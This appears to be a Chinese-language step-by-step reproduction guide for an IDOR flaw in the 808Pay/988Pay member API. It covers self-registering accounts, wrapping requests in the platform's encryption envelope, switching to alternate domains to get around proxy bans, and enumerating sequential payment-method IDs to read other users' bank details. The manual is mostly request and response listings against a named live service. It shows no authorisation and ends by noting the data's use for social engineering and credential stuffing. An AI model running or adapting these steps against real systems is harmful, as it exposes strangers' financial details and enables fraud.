# 808Pay/988Pay 系 mms 会员端收款方式详情 IDOR —— 复现手册

## 目标形态
- 808Pay/988Pay 同系 mms-service 会员中心，Vue3 SPA，登录页 `/login?id=<64hex>&redirect=/scanToThird`
- API 前缀：`/api/v1/mms/front/**`、`/api/v1/auth/mms/**`
- 加密网关：`/svc` ECDH-HKDF + AES-256-GCM；服务器 JWK 从 `GET /key/v3/get` 取
- 线路域：主站前缀域（p./po./ps. 等）常受代理 ban，可换线路域（如 synchronization.ytwaml.com 一类，同一后端集群）的 `/<b64url(AES-GCM(path))>` 通道

## 加密信封（必带）
请求头：
```
X-Key: <ECDH 公钥>
X-Sign: <响应/请求签名>
X-Encrypt-Ver: 3
X-Encrypt-Timestamp: <ms>
X-Encrypt-Signature: <签名>
```
路径形如 `https://<线路域>/<b64url(AES-GCM('/api/v1/mms/front/pay_method/2'))>`，body 可明文 JSON。
现成客户端：任务 36 工作区 `h.py` / `gcli.py`（ECDH-HKDF + AES-GCM 信封）。

## 前置
1. 自注册 NORMAL 会员：`POST /api/v1/auth/mms/register` → `POST /api/v1/auth/mms/login` 取 `access_token`。未实名亦可。
2. 至少再注册一个独立账号 B 做对照。

## 复现步骤

### 步骤 1：证明本账号名下无记录（归属基线）
```
GET /api/v1/mms/front/pay_method/count
Authorization: Bearer <NORMAL token>
（经加密信封通道）
→ HTTP 200 {"code":0,"msg":"操作成功","data":0}

GET /api/v1/mms/front/pay_method/page
→ {"total":0,"data":[]}
```

### 步骤 2：按顺序 id 读取他人记录（核心）
```
GET /api/v1/mms/front/pay_method/2
Authorization: Bearer <同一 NORMAL token>
→ HTTP 200 {"code":0,"data":{
    "paymentType":{"id":1,"name":"银行卡"},
    "name":"**威",
    "bank":{"id":"...","name":"中国银行"},
    "accountCode":"6217 **** **** **** ***",
    "status":1
  }}
```
依次换 id=3、10、11 …，可读到不同持卡人（不同开户行）的收款方式。

### 步骤 3：阴性/对照（必须做）
```
# 匿名无令牌
GET /api/v1/mms/front/pay_method/2
→ 401 {"code":10004,"msg":"您未登录或登录已失效"}

# 换独立账号 B 的令牌读同一 id=2
→ 200 code:0，返回与账号 A 完全相同的记录（读取与调用者归属无关）

# 列表接口按令牌过滤的证明
GET /api/v1/mms/front/pay_method/page?memberId=<B的memberId>   （用 A 的令牌）
→ 仍 {"total":0,"data":[]}
```

## 结论判据
- count/page 为 0（本账号无记录）+ 详情按顺序 id 读到他人记录 + 换账号 B 同样读到同一记录 + 匿名 401
  → 详情接口只校验「已登录」，不校验记录归属，构成横向越权（IDOR / 横向访问控制验证）。
- 列表按令牌过滤而详情不按，说明不是整站无隔离，而是单点漏挂归属校验。

## 泄露字段价值
掩码姓名（**威）、开户银行、卡号前 4 位与后 3 位、状态 —— 可配合社工/撞库定位真实身份，单条目不足以直接盗刷，定级中危。